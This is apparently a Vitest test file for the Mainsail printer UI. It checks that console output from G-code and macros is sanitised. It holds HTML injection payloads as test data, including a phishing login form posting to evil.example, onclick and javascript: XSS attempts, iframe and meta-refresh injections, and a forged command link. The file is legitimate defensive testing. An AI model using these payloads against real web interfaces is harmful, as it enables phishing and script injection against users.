// @vitest-environment jsdom
import { afterEach, describe, expect, it, vi } from 'vitest'
import { componentOptions } from '../setup/mount'
import ConsoleTableEntry from '@/components/console/ConsoleTableEntry.vue'
import ConsoleTextarea from '@/components/inputs/ConsoleTextarea.vue'
import { formatConsoleMessage } from '@/plugins/helpers'
import { actions } from '@/store/server/actions'
import { getters } from '@/store/server/getters'
import { mutations } from '@/store/server/mutations'

vi.mock('@/plugins/toast', () => ({ toast: { error: vi.fn(), success: vi.fn(), info: vi.fn(), warning: vi.fn() } }))
vi.mock('@/plugins/router', () => ({ default: { currentRoute: { value: { path: '/' } } } }))
vi.mock('@/plugins/i18n', () => ({ default: { global: { t: (key: string) => key } } }))

// Console output is untrusted: M118 or RESPOND can echo any markup. Only Mainsail may make a command link.

const PAYLOADS = {
    'style tag': '// Heating<style>body{display:none}</style> done',
    'style attribute overlay':
        '// <div style="position:fixed;inset:0;z-index:99999;background:red">Click to continue</div>',
    'phishing form':
        '// <form action="https://evil.example/login">Password: <input name="password" type="password">' +
        '<select><option>a</option></select><textarea>t</textarea><button>Log in</button></form>',
    'external image': '// Printing <img src="https://evil.example/x.png"> started',
    'fake command link': '// <a class="command text-primary">FIRMWARE_RESTART</a>',
    'event handlers': '// <b onclick="window.__xss=1" onmouseover="window.__xss=2">bold</b>',
    'embedded content':
        '// <iframe src="https://evil.example"></iframe><object data="https://evil.example"></object>' +
        '<embed src="https://evil.example"><video src="https://evil.example/v.mp4"></video>' +
        '<audio src="https://evil.example/a.mp3"></audio><svg><a class="command">G28</a></svg><math><mi>x</mi></math>',
    'head elements':
        '// <link rel="stylesheet" href="https://evil.example/x.css"><meta http-equiv="refresh" content="0">' +
        '<base href="https://evil.example/">text',
}

const TEXT: Record<keyof typeof PAYLOADS, string> = {
    'style tag': 'Heating done',
    'style attribute overlay': 'Click to continue',
    'phishing form': 'Password: atLog in',
    'external image': 'Printing  started',
    'fake command link': 'FIRMWARE_RESTART',
    'event handlers': 'bold',
    'embedded content': '',
    'head elements': 'text',
}

const FORBIDDEN = [
    'style',
    'form',
    'input',
    'button',
    'select',
    'textarea',
    'iframe',
    'object',
    'embed',
    'svg',
    'math',
    'img',
    'video',
    'audio',
    'link',
    'meta',
    'base',
    'div',
    'span',
].join(', ')

function render(html: string): HTMLElement {
    const host = document.createElement('div')
    host.innerHTML = html
    document.body.append(host)
    return host
}

const expectInert = (host: HTMLElement) => {
    expect(host.querySelectorAll(FORBIDDEN)).toHaveLength(0)
    expect(host.querySelectorAll('[class], [style], [id]')).toHaveLength(0)
    for (const element of Array.from(host.querySelectorAll('*'))) {
        expect(element.getAttributeNames().filter((name) => name.startsWith('on'))).toEqual([])
    }
}

const commandClick = componentOptions<Record<string, (event: unknown) => void>>(ConsoleTableEntry).methods.commandClick

/** clicks every link the way ConsoleTableEntry does, returns the commands it emitted */
function clickLinks(html: string): string[] {
    const emitted: string[] = []
    const vm = { $emit: (_name: string, command: string) => emitted.push(command) }
    for (const link of Array.from(render(html).querySelectorAll('a'))) commandClick.call(vm, { target: link })
    return emitted
}

type AddEvent = (context: unknown, payload: unknown) => void
const addEvent = actions.addEvent as unknown as AddEvent

/** returns what the store action commits */
function addedEvent(payload: Record<string, unknown>, filters: string[] = []) {
    const commit = vi.fn()
    addEvent({ commit, rootGetters: { 'gui/console/getConsolefilterRules': filters } }, payload)
    return commit.mock.calls.map(([, event]) => event as { formatMessage: string; type: string })[0]
}

afterEach(() => {
    document.body.innerHTML = ''
})

describe('console output from G-code and macros', () => {
    for (const [name, payload] of Object.entries(PAYLOADS) as [keyof typeof PAYLOADS, string][]) {
        it(`renders a ${name} as inert text`, () => {
            const host = render(formatConsoleMessage(payload))

            expectInert(host)
            expect(host.textContent).toBe(TEXT[name])
        })
    }

    it('keeps line breaks, emphasis and http(s) links', () => {
        const host = render(
            formatConsoleMessage(
                '// <b>Bold</b> <i>it</i> <strong>s</strong> <em>e</em> <u>u</u> <code>c</code>\n' +
                    '// see <a href="https://docs.mainsail.xyz/" target="_top">docs</a> ' +
                    '<a href="javascript:window.__xss=1">js</a> <a href="//evil.example">rel</a>'
            )
        )

        expectInert(host)
        expect(host.querySelectorAll('b, i, strong, em, u, code, br')).toHaveLength(7)
        const links = Array.from(host.querySelectorAll('a'))
        expect(links.map((link) => link.getAttribute('href'))).toEqual(['https://docs.mainsail.xyz/', null, null])
        expect(links[0].target).toBe('_blank')
        expect(links[0].rel).toBe('noopener noreferrer')
        expect(host.textContent).toBe('Bold it s e u csee docs js rel')
    })

    it('an injected command link cannot fill the console input', () => {
        expect(clickLinks(formatConsoleMessage(PAYLOADS['fake command link']))).toEqual([])
        expect(clickLinks(formatConsoleMessage(PAYLOADS['embedded content']))).toEqual([])
        expect(
            clickLinks(addedEvent({ message: PAYLOADS['fake command link'], type: 'response' }).formatMessage)
        ).toEqual([])
        expect(
            clickLinks(addedEvent({ message: '// <a class="command">G28</a> G28', type: 'response' }).formatMessage)
        ).toEqual([])
    })

    it('renders normal messages as before', () => {
        expect(formatConsoleMessage('ok')).toBe('ok')
        expect(formatConsoleMessage('// Klipper state: Ready')).toBe('Klipper state: Ready')
        expect(formatConsoleMessage('!! Move out of range: X<0 & Y>300')).toBe(
            'Move out of range: X&lt;0 &amp; Y&gt;300'
        )
        expect(formatConsoleMessage('B:21.3 /0.0 T0:22.0 /0.0')).toBe('B:21.3 /0.0 T0:22.0 /0.0')
        // "<b" starts a tag that never ends, so the parser drops it
        expect(formatConsoleMessage('ok a<b')).toBe('ok a')
        expect(formatConsoleMessage('// line one\n// line two')).toBe('line one<br>line two')
        expect(formatConsoleMessage('echo: hello\r\nworld')).toBe('hello<br>world')
        expect(formatConsoleMessage('!! Error one\n!! Error two')).toBe('Error one<br>Error two')
    })
})

describe('command links made by Mainsail', () => {
    it('a sent command is a link that fills the input with the command', () => {
        const event = addedEvent({ message: 'G28 X', type: 'command' })

        expect(event.formatMessage).toBe('<a class="command text-primary">G28 X</a>')
        expect(clickLinks(event.formatMessage)).toEqual(['G28 X'])
    })

    it('a sent command with markup in it stays inert', () => {
        const event = addedEvent({
            message: 'M118 <img src="https://evil.example/x"><b style="x">hi</b>',
            type: 'command',
        })

        expect(event.formatMessage).toBe('<a class="command text-primary">M118 <b>hi</b></a>')
    })

    it.each([
        'M118 a < b & c > d',
        'M118 X<Y',
        'M118 a\u00a0b',
        'M118 see <a href="https://docs.mainsail.xyz/">the <b>docs</b></a> now',
        'G28\nG1 X10',
    ])('clicking the sent command %j refills it unchanged', (message) => {
        const state = { events: [] as { formatMessage: string }[] }
        mutations.setGcodeStore(state as never, [{ message, type: 'command', time: 1 }] as never)

        for (const { formatMessage } of [addedEvent({ message, type: 'command' }), state.events[0]]) {
            const host = render(formatMessage)
            const targets = Array.from(host.querySelectorAll('a, b'))
            const $emit = vi.fn()
            for (const target of targets) commandClick.call({ event: { message, type: 'command' }, $emit }, { target })

            expect(host.querySelectorAll('a')).toHaveLength(1)
            expect(host.querySelector('a')?.textContent).toBe(host.textContent)
            expect($emit.mock.calls).toEqual(targets.map(() => ['command-click', message]))
        }
    })

    it('clicking inside a generated link fills in the text of the link', () => {
        const $emit = vi.fn()
        const target = render('<a class="command">A <b>&amp;</b> B</a>').querySelector('b')
        commandClick.call({ event: { type: 'autocomplete' }, $emit }, { target })

        expect($emit).toHaveBeenCalledWith('command-click', 'A & B')
    })

    it('the help text links HELP', () => {
        const events = (getters.getConsoleEvents as (...args: unknown[]) => (r: boolean) => unknown[])(
            { events: [], console_cleared_this_session: false },
            {},
            {},
            {}
        )(true) as { formatMessage: string; message: string }[]
        const help = events[0]

        expect(help.message).not.toContain('<')
        expect(help.formatMessage).toContain('- Type <a class="command text-primary">HELP</a> to get a list')
        expect(clickLinks(help.formatMessage)).toEqual(['HELP'])
    })

    it('an autocomplete list links the command names, its help texts stay inert', () => {
        const dispatch = vi.fn()
        const vm = {
            gcode: 'G',
            helplist: [
                { command: 'G28', help: 'Home <img src="https://evil.example/x"> the axes' },
                { command: 'G29', help: '<a class="command">FIRMWARE_RESTART</a> mesh' },
            ],
            getTextarea: () => ({ selectionStart: 1 }),
            updateGcode: vi.fn(),
            $store: { dispatch },
        }

        componentOptions<Record<string, (event: Event) => void>>(ConsoleTextarea).methods.onAutocomplete.call(
            vm,
            new Event('keydown')
        )

        const payload = dispatch.mock.calls[0][1]
        expect(payload).toEqual({
            message:
                'G28: Home <img src="https://evil.example/x"> the axes\nG29: <a class="command">FIRMWARE_RESTART</a> mesh',
            type: 'autocomplete',
            commands: ['G28', 'G29'],
        })

        const event = addedEvent(payload)
        expect(event.type).toBe('autocomplete')
        expect(event.formatMessage).toBe(
            '<a class="command font-weight-bold">G28</a>: Home  the axes<br>' +
                '<a class="command font-weight-bold">G29</a>: <a>FIRMWARE_RESTART</a> mesh'
        )
        expect(clickLinks(event.formatMessage)).toEqual(['G28', 'G29'])
    })

    it('links whole words only', () => {
        expect(formatConsoleMessage('G28 G280 XG28 G28.', { commands: ['G28'] })).toBe(
            '<a class="command">G28</a> G280 XG28 <a class="command">G28</a>.'
        )
        expect(formatConsoleMessage('a <b>G28</b>', { commands: ['G28', ''], commandClass: '"><img src=x>' })).toBe(
            'a <b><a class="command">G28</a></b>'
        )
    })
})

describe('colours and blocks in console output', () => {
    const COLOURS = [
        'text-success',
        'text-warning',
        'text-error',
        'text-info',
        'text-primary',
        'text-secondary',
        'text-disabled',
    ]

    const expectOnlyColours = (host: HTMLElement) => {
        for (const element of Array.from(host.querySelectorAll('*'))) {
            const allowed =
                element.localName === 'span' ? ['class'] : element.localName === 'a' ? ['href', 'target', 'rel'] : []
            expect(element.getAttributeNames().filter((name) => !allowed.includes(name))).toEqual([])
            for (const token of Array.from(element.classList)) expect(COLOURS).toContain(token)
        }
    }

    it('keeps text colours on spans, drops Vuetify 2 colour names', () => {
        const html = formatConsoleMessage(
            '// <span class="text-success">OK</span> <span style="color:#f00">red</span> <font color=red>f</font> ' +
                '<span class="error--text text-warning text-error">e</span>'
        )

        expect(html).toBe(
            '<span class="text-success">OK</span> <span>red</span> f <span class="text-warning text-error">e</span>'
        )
        expectOnlyColours(render(html))
    })

    it('separates block elements with line breaks instead of joining their text', () => {
        expect(formatConsoleMessage('<div>line1</div><div>line2</div><p>para</p>')).toBe('line1<br>line2<br>para')
        expect(formatConsoleMessage('<ul><li>one</li><li>two</li></ul>')).toBe('one<br>two')
        expect(formatConsoleMessage('<ol>\n<li>one</li>\n<li>two</li>\n</ol>')).toBe('<br>one<br>two<br>')
        expect(formatConsoleMessage('before<h1>Title</h1>after')).toBe('before<br>Title<br>after')
        expect(formatConsoleMessage('a<hr>b')).toBe('a<br>b')
        expect(formatConsoleMessage('<pre>code</pre><blockquote>quote</blockquote>')).toBe('code<br>quote')
        expect(formatConsoleMessage('<details><summary>S</summary>body</details>')).toBe('S<br>body')
        expect(formatConsoleMessage('<table><tr><th>X</th><th>Y</th></tr><tr><td>1</td><td>2</td></tr></table>')).toBe(
            'X Y<br>1 2'
        )
        expect(formatConsoleMessage('<b>bold</b><div>x</div>')).toBe('<b>bold</b><br>x')
    })

    it('drops every class but the colours, and every other attribute', () => {
        const cases: [string, string][] = [
            ['<span class="command">G28</span>', '<span>G28</span>'],
            ['<span class="text-success command">G28</span>', '<span class="text-success">G28</span>'],
            ['<span class="evil d-none">x</span>', '<span>x</span>'],
            ['<span class="constructor __proto__ toString">x</span>', '<span>x</span>'],
            ['<span style="position:fixed;inset:0">x</span>', '<span>x</span>'],
            ['<span id="app" data-x="1" aria-hidden="true" title="t">x</span>', '<span>x</span>'],
            ['<span onclick="window.__xss=1" class="text-info">x</span>', '<span class="text-info">x</span>'],
            ['<b class="text-error">b</b><a class="text-error command">a</a>', '<b>b</b><a>a</a>'],
        ]
        for (const [input, output] of cases) {
            const html = formatConsoleMessage(input)
            expect(html, input).toBe(output)
            expectOnlyColours(render(html))
        }
    })

    it('a coloured span cannot fill the console input', () => {
        const message = '// <span class="text-error">FIRMWARE_RESTART</span> <a><span class="text-error">G28</span></a>'

        expect(clickLinks(formatConsoleMessage(message))).toEqual([])
        expect(clickLinks(addedEvent({ message, type: 'response' }).formatMessage)).toEqual([])
        const host = render(formatConsoleMessage(message))
        const emitted: string[] = []
        for (const span of Array.from(host.querySelectorAll('span')))
            commandClick.call({ $emit: (_name: string, command: string) => emitted.push(command) }, { target: span })
        expect(emitted).toEqual([])
    })

    it('links commands inside a coloured span', () => {
        const html = formatConsoleMessage('<span class="text-warning">run G28</span>', { commands: ['G28'] })

        expect(html).toBe('<span class="text-warning">run <a class="command">G28</a></span>')
        expect(clickLinks(html)).toEqual(['G28'])
    })
})

describe('console filters', () => {
    it('hides temperature reports with the hide-temperatures rule', () => {
        const rule = '^(?:ok\\s+)?(B|C|T\\d*):'

        expect(addedEvent({ message: 'B:21.3 /0.0 T0:22.0 /0.0', type: 'response' }, [rule])).toBeUndefined()
        expect(addedEvent({ message: 'ok B:21.3 /0.0 T0:22.0 /0.0', type: 'response' }, [rule])).toBeUndefined()
        expect(addedEvent({ message: '// Klipper state: Ready', type: 'response' }, [rule]).formatMessage).toBe(
            'Klipper state: Ready'
        )
    })
})
